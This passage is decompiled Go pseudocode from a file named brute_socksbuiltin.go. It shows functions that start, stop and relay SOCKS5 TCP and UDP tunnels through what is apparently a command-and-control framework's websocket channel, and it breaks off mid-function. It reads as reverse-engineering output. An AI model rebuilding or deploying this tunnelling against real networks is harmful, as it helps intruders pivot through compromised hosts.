
/* ---- main.br_get_socks  @ ./brute_socksbuiltin.go:15  ---- */
// main.br_get_socks
_2__QWORDs __golang main.br_get_socks(__int64 a1, _QWORD *a2)
{
  __int64 v2; // r14
  _QWORD *v3; // rax
  void *v4; // rdx
  _QWORD *v5; // rax
  void *v6; // rcx
  _QWORD *v7; // rax
  __int64 v8; // rcx
  void **v9; // r11
  __int64 *v10; // rax
  _QWORD *v11; // rax
  void *v12; // rdx
  void **v13; // r11
  _QWORD *v14; // rax
  void *v15; // rcx
  __int64 v16; // rbx
  _QWORD *v17; // rax
  __int64 v18; // rcx
  void **v19; // r11
  __int64 v22; // [rsp+30h] [rbp-B0h]
  __int64 v23; // [rsp+38h] [rbp-A8h]
  __int64 v24; // [rsp+40h] [rbp-A0h]
  __int64 v25; // [rsp+48h] [rbp-98h]
  __int64 v26; // [rsp+50h] [rbp-90h]
  __int64 v27; // [rsp+58h] [rbp-88h]
  void *v28; // [rsp+60h] [rbp-80h]
  __int64 v29; // [rsp+68h] [rbp-78h]
  _QWORD *v30; // [rsp+70h] [rbp-70h]
  _QWORD v31[13]; // [rsp+78h] [rbp-68h] BYREF
  __int64 v32; // [rsp+E8h] [rbp+8h]
  _QWORD *v33; // [rsp+F0h] [rbp+10h]
  _2__QWORDs v34; // 0:kr00_16.16
  _2__QWORDs result; // 0:rax.8,8:rbx.8

  while ( (unsigned __int64)&v31[3] <= *(_QWORD *)(v2 + 16) )
  {
    v32 = a1;
    v33 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v32;
    a2 = v33;
  }
  v30 = a2;
  v24 = a1;
  v26 = runtime.makemap_small(a1);
  v3 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "access", 6);
  *v3 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v4 = (void *)v3[1];
    *runtime.gcWriteBarrier1() = v4;
  }
  v3[1] = &unk_B2D6C8;
  v5 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "status", 6);
  *v5 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v6 = (void *)v5[1];
    *runtime.gcWriteBarrier1() = v6;
  }
  v5[1] = &unk_B2D6C0;
  v29 = runtime.convT64(v24);
  v7 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "task", 4);
  *v7 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    v8 = v29;
    *v9 = (void *)v29;
    v9[1] = (void *)v7[1];
  }
  else
  {
    v8 = v29;
  }
  v7[1] = v8;
  v27 = runtime.makemap_small(v7);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898F0);
  memset(v31, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59110, v31);
  while ( v31[0] != 0 )
  {
    if ( *(RTYPE **)v31[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v31[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v25 = *(_QWORD *)v31[0];
    v22 = *(_QWORD *)(v31[0] + 8LL);
    v10 = (__int64 *)runtime.mapaccess1_faststr(
                       &`RTYPE_map[string]interface {}`,
                       *(_QWORD *)(v31[1] + 8LL),
                       "socks_port",
                       10);
    v23 = *v10;
    v28 = (void *)v10[1];
    v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v27, v25, v22);
    *v11 = v23;
    if ( dword_B89DB0 != 0 )
    {
      v13 = runtime.gcWriteBarrier2();
      v12 = v28;
      *v13 = v28;
      v13[1] = (void *)v11[1];
    }
    else
    {
      v12 = v28;
    }
    v11[1] = v12;
    v14 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "status", 6);
    *v14 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v15 = (void *)v14[1];
      *runtime.gcWriteBarrier1() = v15;
    }
    v14[1] = &unk_B2D6C8;
    runtime.mapiternext(v31);
  }
  v16 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
  if ( (_DWORD)v16 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898F0, v16);
  v17 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "socks_info", 10);
  *v17 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v19 = runtime.gcWriteBarrier2();
    v18 = v27;
    *v19 = (void *)v27;
    v19[1] = (void *)v17[1];
  }
  else
  {
    v18 = v27;
  }
  v17[1] = v18;
  v34 = main.write_websocket(v30, v26);
  result._0 = v34._0;
  result._1 = v34._1;
  return result;
}


/* ---- main.br_stop_socks  @ ./brute_socksbuiltin.go:32  ---- */
// main.br_stop_socks
_2__QWORDs __golang main.br_stop_socks(__int64 a1, _QWORD *a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  void *v11; // rax
  __int64 v12; // rbx
  __int64 v13; // rax
  __int64 v14; // rax
  __int64 v17; // [rsp+8h] [rbp-68h]
  __int64 v18; // [rsp+10h] [rbp-60h]
  __int64 v19; // [rsp+18h] [rbp-58h]
  __int64 v20; // [rsp+30h] [rbp-40h]
  __int64 v21; // [rsp+38h] [rbp-38h] BYREF
  _QWORD *v22; // [rsp+40h] [rbp-30h]
  __int128 v23; // [rsp+48h] [rbp-28h] BYREF
  __int128 v24; // [rsp+58h] [rbp-18h]
  __int64 v25; // [rsp+78h] [rbp+8h]
  _QWORD *v26; // [rsp+80h] [rbp+10h]
  __int64 v27; // [rsp+88h] [rbp+18h]
  `struct { F uintptr; .autotmp_12 string }` *`p_struct { F uintptr; .autotmp_12 string }`; // 0:rax.8
  __QWORD__BYTE v29; // 0:kr00_16.16
  _2__QWORDs v30; // 0:kr10_16.16
  _2__QWORDs v31; // 0:kr40_16.16
  _3__QWORDs v32; // 0:kr20_24.24
  _2__QWORDs result; // 0:rax.8,8:rbx.8

  while ( (unsigned __int64)&v21 <= *(_QWORD *)(v3 + 16) )
  {
    v25 = a1;
    v26 = a2;
    v27 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v25;
    a2 = v26;
    a3 = v27;
  }
  v22 = a2;
  v21 = a3;
  v17 = a1;
  v18 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v18, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v18, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v20 = runtime.convT64(v17);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v18, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v20;
    *v10 = (void *)v20;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v20;
  }
  v8[1] = v9;
  v29 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v21, &unk_84C0FC, 3);
  if ( v29._1 != 0 )
  {
    if ( *(RTYPE **)v29._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v29._0, &RTYPE_string, &`RTYPE_interface {}`);
    v19 = *(_QWORD *)(v29._0 + 8LL);
    v32 = main.parse_bgr_cmd(
            (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
            6,
            (void *)*(_QWORD *)v19,
            *(_QWORD *)(v19 + 8),
            "socks_stop",
            10,
            (__int64)&unk_84C120,
            3,
            1);
    if ( LOBYTE(v32._0) == 0 )
    {
      v11 = *(void **)v19;
      v12 = *(_QWORD *)(v19 + 8);
      v23 = 0;
      v24 = 0;
      v13 = runtime.convTstring(v11, v12);
      *(_QWORD *)&v23 = &RTYPE_string;
      *((_QWORD *)&v23 + 1) = v13;
      v14 = runtime.convTstring(v32._1, v32._2);
      *(_QWORD *)&v24 = &RTYPE_string;
      *((_QWORD *)&v24 + 1) = v14;
      v30 = fmt.Sprintf("Error: [%s] => %s", 17, &v23, 2, 2);
      `p_struct { F uintptr; .autotmp_12 string }` = (`struct { F uintptr; .autotmp_12 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_12 string }`);
      `p_struct { F uintptr; .autotmp_12 string }`->.F = (uintptr)main.br_stop_socks.func1;
      `p_struct { F uintptr; .autotmp_12 string }`->.autotmp_12.len = v30._1;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = (void *)v30._0;
      `p_struct { F uintptr; .autotmp_12 string }`->.autotmp_12.str = (uint8 *)v30._0;
      runtime.newproc(`p_struct { F uintptr; .autotmp_12 string }`);
    }
  }
  v31 = main.write_websocket(v22, v18);
  result._0 = v31._0;
  result._1 = v31._1;
  return result;
}


/* ---- main.br_stop_socks.func1  @ ./brute_socksbuiltin.go:41  ---- */


/* ---- main.tunnelSocks5Udp  @ ./brute_socksbuiltin.go:47  ---- */
// main.tunnelSocks5Udp
__int64 __golang main.tunnelSocks5Udp(void *a1, __int64 a2, _QWORD *a3, void *a4)
{
  __int64 v4; // r14
  _2__QWORDs (__golang *v5)(void *); // rdx
  __int64 v6; // rax
  unsigned __int64 v7; // rcx
  __int64 v8; // rax
  __int64 v9; // rcx
  __int64 v10; // rbx
  __int64 v11; // rdi
  __int64 v12; // rsi
  char v13; // r10
  char *v14; // rdx
  char *v15; // r10
  char *v16; // r11
  __int64 v17; // r12
  __int64 v18; // rcx
  _QWORD *v19; // rax
  void *v20; // rsi
  void **v21; // r11
  _QWORD *v22; // rax
  void *v23; // rdx
  void **v24; // r11
  __int64 v25; // rbx
  __int64 v26; // rax
  __int64 v27; // rax
  __int64 v28; // rax
  __int64 v29; // rax
  __int64 v30; // rax
  __int64 v31; // rax
  uint8 *v32; // rcx
  void **v33; // r11
  __int64 v34; // rax
  __int64 v35; // rax
  __int64 v36; // rax
  __int64 v37; // rax
  __int64 v38; // rax
  __int64 i; // rax
  __int64 v40; // rax
  __int64 v41; // rbx
  __int64 result; // rax
  __int64 v43; // rbx
  __int16 v44; // [rsp+2h] [rbp-158h]
  __int16 v45; // [rsp+4h] [rbp-156h]
  int v46; // [rsp+6h] [rbp-154h]
  __int64 v47; // [rsp+12h] [rbp-148h]
  __int64 v48; // [rsp+2Ah] [rbp-130h]
  __int64 v49; // [rsp+32h] [rbp-128h] BYREF
  __int64 v50; // [rsp+3Ah] [rbp-120h]
  __int64 v51; // [rsp+42h] [rbp-118h]
  __int64 v52; // [rsp+4Ah] [rbp-110h]
  unsigned __int64 v53; // [rsp+52h] [rbp-108h]
  __int64 v54; // [rsp+5Ah] [rbp-100h]
  __int64 v55; // [rsp+62h] [rbp-F8h]
  _QWORD *v56; // [rsp+6Ah] [rbp-F0h]
  void *v57; // [rsp+72h] [rbp-E8h]
  __int64 v58; // [rsp+7Ah] [rbp-E0h]
  __int64 v59; // [rsp+82h] [rbp-D8h]
  __int64 v60; // [rsp+8Ah] [rbp-D0h]
  __int64 v61; // [rsp+92h] [rbp-C8h]
  __int64 v62; // [rsp+9Ah] [rbp-C0h]
  __int64 v63; // [rsp+A2h] [rbp-B8h]
  __int64 v64; // [rsp+AAh] [rbp-B0h]
  uint8 *v65; // [rsp+B2h] [rbp-A8h]
  __int64 v66; // [rsp+BAh] [rbp-A0h]
  __int128 v67; // [rsp+C2h] [rbp-98h] BYREF
  __int64 (__golang *v68)(int, int, int, int, int, int, int, int, int, char); // [rsp+D2h] [rbp-88h] BYREF
  __int128 v69; // [rsp+DAh] [rbp-80h]
  __int128 v70; // [rsp+EAh] [rbp-70h] BYREF
  __int128 v71; // [rsp+FAh] [rbp-60h]
  __int128 v72; // [rsp+10Ah] [rbp-50h] BYREF
  __int128 v73; // [rsp+11Ah] [rbp-40h]
  __int128 v74; // [rsp+12Ah] [rbp-30h]
  __int128 v75; // [rsp+13Ah] [rbp-20h]
  __int64 (__golang **v76)(int, int, int, int, int, int, int, int, int, char); // [rsp+14Ah] [rbp-10h]
  void *v77; // [rsp+162h] [rbp+8h]
  void *v78; // [rsp+162h] [rbp+8h]
  __int64 v79; // [rsp+16Ah] [rbp+10h]
  __int64 v80; // [rsp+16Ah] [rbp+10h]
  _QWORD *v81; // [rsp+172h] [rbp+18h]
  _QWORD *v82; // [rsp+172h] [rbp+18h]
  void *v83; // [rsp+17Ah] [rbp+20h]
  void *v84; // [rsp+17Ah] [rbp+20h]
  `struct { F uintptr; .autotmp_70 string }` *`p_struct { F uintptr; .autotmp_70 string }`; // 0:rax.8
  _2__DWORDs v86; // 0:kr18_8.8
  _2__QWORDs v87; // 0:kr50_16.16
  _2__QWORDs v88; // 0:kr80_16.16
  _2__QWORDs v89; // 0:kr90_16.16
  _2__QWORDs v90; // 0:krA0_16.16
  _2__QWORDs v91; // 0:krC0_16.16
  _2__QWORDs v92; // 0:krD0_16.16
  _2__QWORDs v93; // 0:krE0_16.16
  _2__QWORDs v94; // 0:krF0_16.16
  _2__QWORDs v95; // 0:kr120_16.16
  _2__QWORDs v96; // 0:kr130_16.16
  _2__QWORDs v97; // 0:kr140_16.16
  _2__QWORDs v98; // 0:kr150_16.16
  _2__QWORDs v99; // 0:kr160_16.16
  _2__QWORDs v100; // 0:kr170_16.16
  _2__QWORDs v101; // 0:kr1C0_16.16
  _2__QWORDs v102; // 0:kr1D0_16.16
  _2__QWORDs v103; // 0:kr1F0_16.16
  _3__QWORDs v104; // 0:kr00_24.24
  _3__QWORDs v105; // 0:kr28_24.24
  _3__QWORDs v106; // 0:kr60_24.24
  _3__QWORDs v107; // 0:kr100_24.24
  _3__QWORDs v108; // 0:kr180_24.24
  _3__QWORDs v109; // 0:kr1A8_24.24

  while ( (unsigned __int64)&v49 <= *(_QWORD *)(v4 + 16) )
  {
    v78 = a1;
    v80 = a2;
    v82 = a3;
    v84 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v78;
    a2 = v80;
    a3 = v82;
    a4 = v84;
  }
  v76 = nullptr;
  v81 = a3;
  v83 = a4;
  v77 = a1;
  v79 = a2;
  v97 = ((_2__QWORDs (__golang *)(void *))a3[4])(a4);
  v98 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v97._0 + 32LL))(v97._1);
  v104 = strings.genSplit(v98._0, v98._1, &unk_90EFD8, 1, 0, -1);
  if ( v104._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v5 = (_2__QWORDs (__golang *)(void *))v81[4];
  v59 = *(_QWORD *)v104._0;
  v48 = *(_QWORD *)(v104._0 + 8LL);
  v99 = v5(v83);
  v100 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v99._0 + 32LL))(v99._1);
  v105 = strings.genSplit(v100._0, v100._1, &unk_90EFD8, 1, 0, -1);
  if ( v105._1 <= 1u )
    runtime.panicIndex(1, v105._1, v105._1);
  for ( i = strconv.Atoi(*(_QWORD *)(v105._0 + 16LL), *(_QWORD *)(v105._0 + 24LL))._0; ; i = v47 + 1 )
  {
    v47 = i;
    v86 = strconv.FormatInt(i, 10);
    LODWORD(v40) = v86._0;
    LODWORD(v41) = v86._1;
    v87 = runtime.concatstring2(0, &unk_90EFD8, 1, v40, v41);
    v108 = net.ListenPacket(&unk_84C14D, 3, v87._0, v87._1);
    result = v108._0;
    if ( v108._2 == 0 )
      break;
    if ( v47 == 65534 )
      return result;
  }
  v57 = (void *)v108._1;
  v68 = main.tunnelSocks5Udp.func1;
  v69 = *(_OWORD *)&v108._0;
  v76 = &v68;
  v106 = strings.genSplit(v59, v48, &unk_90F040, 1, 0, -1);
  if ( v106._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v56 = (_QWORD *)v106._0;
  v88 = strconv.Atoi(*(_QWORD *)v106._0, *(_QWORD *)(v106._0 + 8LL));
  LOBYTE(v46) = v88._0;
  if ( v106._1 <= 1u )
    runtime.panicIndex(1, v88._1, 1);
  v89 = strconv.Atoi(v56[2], v56[3]);
  BYTE1(v46) = v89._0;
  if ( v106._1 <= 2u )
    runtime.panicIndex(2, v89._1, 2);
  v90 = strconv.Atoi(v56[4], v56[5]);
  BYTE2(v46) = v90._0;
  if ( v106._1 <= 3u )
    runtime.panicIndex(3, v90._1, 3);
  HIBYTE(v46) = strconv.Atoi(v56[6], v56[7])._0;
  v44 = __builtin_rotateleft16(v47, 8);
  *(_DWORD *)runtime.newobject(&`RTYPE_[4]uint8`) = 16777221;
  v6 = runtime.growslice(4, &RTYPE_uint8);
  *(_DWORD *)(v6 + 4) = v46;
  if ( v7 < 0xA )
    v6 = runtime.growslice(2, &RTYPE_uint8);
  *(_WORD *)(v6 + 8) = v44;
  v109 = ((_3__QWORDs (__golang *)(void *, __int64, __int64, unsigned __int64))v81[10])(v83, v6, 10, v7);
  if ( v109._1 != 0 )
  {
    v101 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v109._1 + 24LL))(v109._2);
    v67 = 0;
    v34 = runtime.convTstring(v101._0, v101._1);
    *(_QWORD *)&v67 = &RTYPE_string;
    *((_QWORD *)&v67 + 1) = v34;
    v95 = fmt.Sprintf("Socks5 client disconnected: %s", 30, &v67, 1, 1);
    v35 = main.socks_telemetry_logger(v95._0, v95._1);
    return ((__int64 (__golang *)(__int64))*v76)(v35);
  }
  else
  {
    v66 = runtime.makeslice(&RTYPE_uint8, 0xFFFF, 0xFFFF);
    v8 = (*(__int64 (__golang **)(void *, __int64, __int64, __int64))(v108._0 + 40LL))(v57, v66, 0xFFFF, 0xFFFF);
    if ( v8 > 0 && *(_BYTE *)v66 == 0 )
    {
      v51 = v11;
      v62 = v12;
      v13 = *(_BYTE *)(v66 + 1);
      if ( v13 != 0 || *(_BYTE *)(v66 + 2) != 0 )
      {
        if ( v13 == 0 && *(_BYTE *)(v66 + 2) != 0 )
        {
          main.socks_telemetry_logger((__int64)"Socks5 UDP datagram fragmentation not supported", 47);
          v12 = v62;
          v11 = v51;
        }
      }
      else if ( *(_BYTE *)(v66 + 3) == 1 )
      {
        v54 = v10;
        v64 = v9;
        v53 = v8;
        v14 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v66 + 4);
        v15 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v66 + 5);
        v16 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v66 + 6);
        v17 = *(unsigned __int8 *)(v66 + 7);
        *(_QWORD *)&v72 = &RTYPE_uint8;
        *((_QWORD *)&v72 + 1) = v14;
        *(_QWORD *)&v73 = &RTYPE_uint8;
        *((_QWORD *)&v73 + 1) = v15;
        *(_QWORD *)&v74 = &RTYPE_uint8;
        *((_QWORD *)&v74 + 1) = v16;
        *(_QWORD *)&v75 = &RTYPE_uint8;
        *((_QWORD *)&v75 + 1) = (char *)&unk_B2D6C0 + 8 * v17;
        v91 = fmt.Sprintf("%d.%d.%d.%d", 11, &v72, 4, 4);
        if ( v53 > 0xFFFF )
          runtime.panicSliceAcap(v91._0, v91._1, v53);
        if ( v53 < 0xA )
          runtime.panicSliceB(10, v91._1);
        v45 = *(_WORD *)(v66 + 8);
        v49 = v91._1;
        v60 = v91._0;
        v102 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v54 + 32))(v64);
        v43 = v102._1;
        v58 = v102._0;
        v18 = v102._0;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
        {
          `sync.(*Mutex).lockSlow`(&stru_B898F0);
          v18 = v58;
          v43 = v102._1;
        }
        v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v18, v43);
        *v19 = v81;
        if ( dword_B89DB0 != 0 )
        {
          v21 = runtime.gcWriteBarrier2();
          v20 = v83;
          *v21 = v83;
          v21[1] = (void *)v19[1];
        }
        else
        {
          v20 = v83;
        }
        v19[1] = v20;
        v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]net.PacketConn`, qword_B59130, v58, v102._1);
        *v22 = v108._0;
        if ( dword_B89DB0 != 0 )
        {
          v24 = runtime.gcWriteBarrier2();
          v23 = v57;
          *v24 = v57;
          v24[1] = (void *)v22[1];
        }
        else
        {
          v23 = v57;
        }
        v22[1] = v23;
        v25 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
        if ( (_DWORD)v25 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898F0, v25);
        v92 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v66 + 10, v53 - 10, 65525);
        v63 = v92._0;
        v52 = v92._1;
        v72 = 0;
        v73 = 0;
        v74 = 0;
        v75 = 0;
        v26 = runtime.convTstring(v58, v102._1);
        *(_QWORD *)&v72 = &RTYPE_string;
        *((_QWORD *)&v72 + 1) = v26;
        v27 = runtime.convTstring(v60, v49);
        *(_QWORD *)&v73 = &RTYPE_string;
        *((_QWORD *)&v73 + 1) = v27;
        v28 = runtime.convT64((unsigned __int16)__builtin_rotateleft16(v45, 8));
        *(_QWORD *)&v74 = &RTYPE_int;
        *((_QWORD *)&v74 + 1) = v28;
        v29 = runtime.convTstring(v63, v52);
        *(_QWORD *)&v75 = &RTYPE_string;
        *((_QWORD *)&v75 + 1) = v29;
        v93 = fmt.Sprintf("socksudp_init %s %s %d %s", 25, &v72, 4, 4);
        v107 = main.parse_bgr_cmd(
                 (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
                 6,
                 v77,
                 v79,
                 (const char *)v93._0,
                 v93._1,
                 (__int64)&unk_84C120,
                 3,
                 1);
        if ( LOBYTE(v107._0) == 0 )
        {
          v50 = v107._2;
          v61 = v107._1;
          v70 = 0;
          v71 = 0;
          v30 = runtime.convTstring(v77, v79);
          *(_QWORD *)&v70 = &RTYPE_string;
          *((_QWORD *)&v70 + 1) = v30;
          v31 = runtime.convTstring(v61, v50);
          *(_QWORD *)&v71 = &RTYPE_string;
          *((_QWORD *)&v71 + 1) = v31;
          v94 = fmt.Sprintf("Error: [%s] => %s", 17, &v70, 2, 2);
          v55 = v94._1;
          v65 = (uint8 *)v94._0;
          `p_struct { F uintptr; .autotmp_70 string }` = (`struct { F uintptr; .autotmp_70 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_70 string }`);
          `p_struct { F uintptr; .autotmp_70 string }`->.F = (uintptr)main.tunnelSocks5Udp.func2;
          `p_struct { F uintptr; .autotmp_70 string }`->.autotmp_70.len = v55;
          if ( dword_B89DB0 != 0 )
          {
            v33 = runtime.gcWriteBarrier1();
            v32 = v65;
            *v33 = v65;
          }
          else
          {
            v32 = v65;
          }
          `p_struct { F uintptr; .autotmp_70 string }`->.autotmp_70.str = v32;
          runtime.newproc(`p_struct { F uintptr; .autotmp_70 string }`);
        }
        do
        {
          v38 = runtime.makeslice(&RTYPE_uint8, 1024, 1024);
          v10 = ((_2__QWORDs (__golang *)(void *, __int64, __int64, __int64))v81[5])(v83, v38, 1024, 1024)._1;
        }
        while ( v10 == 0 );
        v12 = v62;
        v11 = v51;
      }
    }
    if ( v11 != 0 )
    {
      v103 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v11 + 24))(v12);
      v67 = 0;
      v36 = runtime.convTstring(v103._0, v103._1);
      *(_QWORD *)&v67 = &RTYPE_string;
      *((_QWORD *)&v67 + 1) = v36;
      v96 = fmt.Sprintf("Socks5 client disconnected: %s", 30, &v67, 1, 1);
      v37 = main.socks_telemetry_logger(v96._0, v96._1);
      return ((__int64 (__golang *)(__int64))*v76)(v37);
    }
    else
    {
      return ((__int64 (__golang *)(__int64 (__golang *)(int, int, int, int, int, int, int, int, int, char), __int64, __int64, _QWORD, __int64))*v76)(
               *v76,
               v10,
               v9,
               0,
               v12);
    }
  }
}


/* ---- main.tunnelSocks5Udp.func1  @ ./brute_socksbuiltin.go:64  ---- */


/* ---- main.tunnelSocks5Udp.func2  @ ./brute_socksbuiltin.go:106  ---- */


/* ---- main.socks5Handler  @ ./brute_socksbuiltin.go:126  ---- */
// main.socks5Handler
__int64 __golang main.socks5Handler(void *a1, __int64 a2, __int64 a3, void *a4)
{
  __int64 v4; // r14
  __int64 result; // rax
  __int64 v6; // rcx
  __int64 v7; // rbx
  char v8; // r12
  char v9; // r12
  __int64 v10; // rsi
  __int64 v11; // rdx
  __int64 v12; // rsi
  __int64 v13; // rax
  char *v14; // rdx
  char *v15; // r9
  char *v16; // r10
  __int64 v17; // r12
  __int64 v18; // [rsp+0h] [rbp-80h]
  unsigned __int64 v19; // [rsp+8h] [rbp-78h]
  __int64 v20; // [rsp+10h] [rbp-70h]
  __int64 v21; // [rsp+18h] [rbp-68h]
  __int64 v22; // [rsp+20h] [rbp-60h]
  _QWORD v23[2]; // [rsp+28h] [rbp-58h] BYREF
  _QWORD v24[9]; // [rsp+38h] [rbp-48h] BYREF
  void *v25; // [rsp+88h] [rbp+8h]
  void *v26; // [rsp+88h] [rbp+8h]
  __int64 v27; // [rsp+90h] [rbp+10h]
  __int64 v28; // [rsp+90h] [rbp+10h]
  __int64 v29; // [rsp+98h] [rbp+18h]
  __int64 v30; // [rsp+98h] [rbp+18h]
  void *v31; // [rsp+A0h] [rbp+20h]
  void *v32; // [rsp+A0h] [rbp+20h]
  _2__QWORDs v33; // 0:kr00_16.16
  _2__QWORDs v34; // 0:kr10_16.16
  _2__QWORDs v35; // 0:kr20_16.16
  _2__QWORDs v36; // 0:kr30_16.16

  while ( (unsigned __int64)&v24[1] <= *(_QWORD *)(v4 + 16) )
  {
    v26 = a1;
    v28 = a2;
    v30 = a3;
    v32 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v26;
    a2 = v28;
    a3 = v30;
    a4 = v32;
  }
  v29 = a3;
  v31 = a4;
  v27 = a2;
  v25 = a1;
  v22 = runtime.makeslice(&RTYPE_uint8, 1024, 1024);
  result = (*(__int64 (__golang **)(void *, __int64, __int64, __int64))(v29 + 40))(v31, v22, 1024, 1024);
  if ( result <= 0 )
  {
LABEL_20:
    if ( v7 != 0 )
    {
      v36 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v7 + 24))(v6);
      v23[0] = &RTYPE_string;
      v23[1] = runtime.convTstring(v36._0, v36._1);
      v35 = fmt.Sprintf("Socks5 client disconnected: %s", 30, v23, 1, 1);
      return main.socks_telemetry_logger(v35._0, v35._1);
    }
    return result;
  }
  if ( (unsigned __int64)result > 0x400 )
    runtime.panicSliceAcap(result, v7, result);
  if ( result >= 10 )
  {
    v18 = v7;
    v21 = v6;
    v8 = *(_BYTE *)(v22 + 1);
    if ( v8 == 1 )
    {
      v9 = *(_BYTE *)(v22 + 3);
      if ( v9 == 1 )
      {
        v14 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v22 + 4);
        v15 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v22 + 5);
        v16 = (char *)&unk_B2D6C0 + 8 * *(unsigned __int8 *)(v22 + 6);
        v17 = *(unsigned __int8 *)(v22 + 7);
        v24[0] = &RTYPE_uint8;
        v24[1] = v14;
        v24[2] = &RTYPE_uint8;
        v24[3] = v15;
        v24[4] = &RTYPE_uint8;
        v24[5] = v16;
        v24[6] = &RTYPE_uint8;
        v24[7] = (char *)&unk_B2D6C0 + 8 * v17;
        v34 = fmt.Sprintf("%d.%d.%d.%d", 11, v24, 4, 4);
        v11 = (unsigned __int16)__builtin_rotateleft16(*(_WORD *)(v22 + 8), 8);
        v12 = v34._0;
        v13 = v34._1;
      }
      else if ( v9 == 3 )
      {
        v10 = *(unsigned __int8 *)(v22 + 4);
        if ( (unsigned __int64)(v10 + 5) < 5 )
          runtime.panicSliceB(5, v7);
        v20 = *(unsigned __int8 *)(v22 + 4);
        v19 = v10 + 5;
        v33 = runtime.slicebytetostring(0, v22 + 5, v10);
        if ( (unsigned __int64)(v20 + 7) > 0x400 )
          runtime.panicSliceAcap(v33._0, v33._1, v20 + 7);
        if ( v20 + 7 < v19 )
          runtime.panicSliceB(v19, v33._1);
        v11 = (unsigned __int16)__builtin_rotateleft16(*(_WORD *)(v22 + (((v20 - 1019) >> 63) & v19)), 8);
        v12 = v33._0;
        v13 = v33._1;
      }
      else
      {
        v13 = 0;
        v11 = 0;
        v12 = 0;
      }
      result = main.socksTcpHandler(v25, v27, v12, v13, v11, v29, v31, 1);
    }
    else if ( v8 == 3 )
    {
      result = main.tunnelSocks5Udp(v25, v27, (_QWORD *)v29, v31);
    }
    else
    {
      result = main.socks_telemetry_logger((__int64)"Socks5 'BIND' is not supported", 30);
    }
    v6 = v21;
    v7 = v18;
    goto LABEL_20;
  }
  return result;
}


/* ---- main.socksTcpHandler  @ ./brute_socksbuiltin.go:159  ---- */
// main.socksTcpHandler
__int64 __golang main.socksTcpHandler(
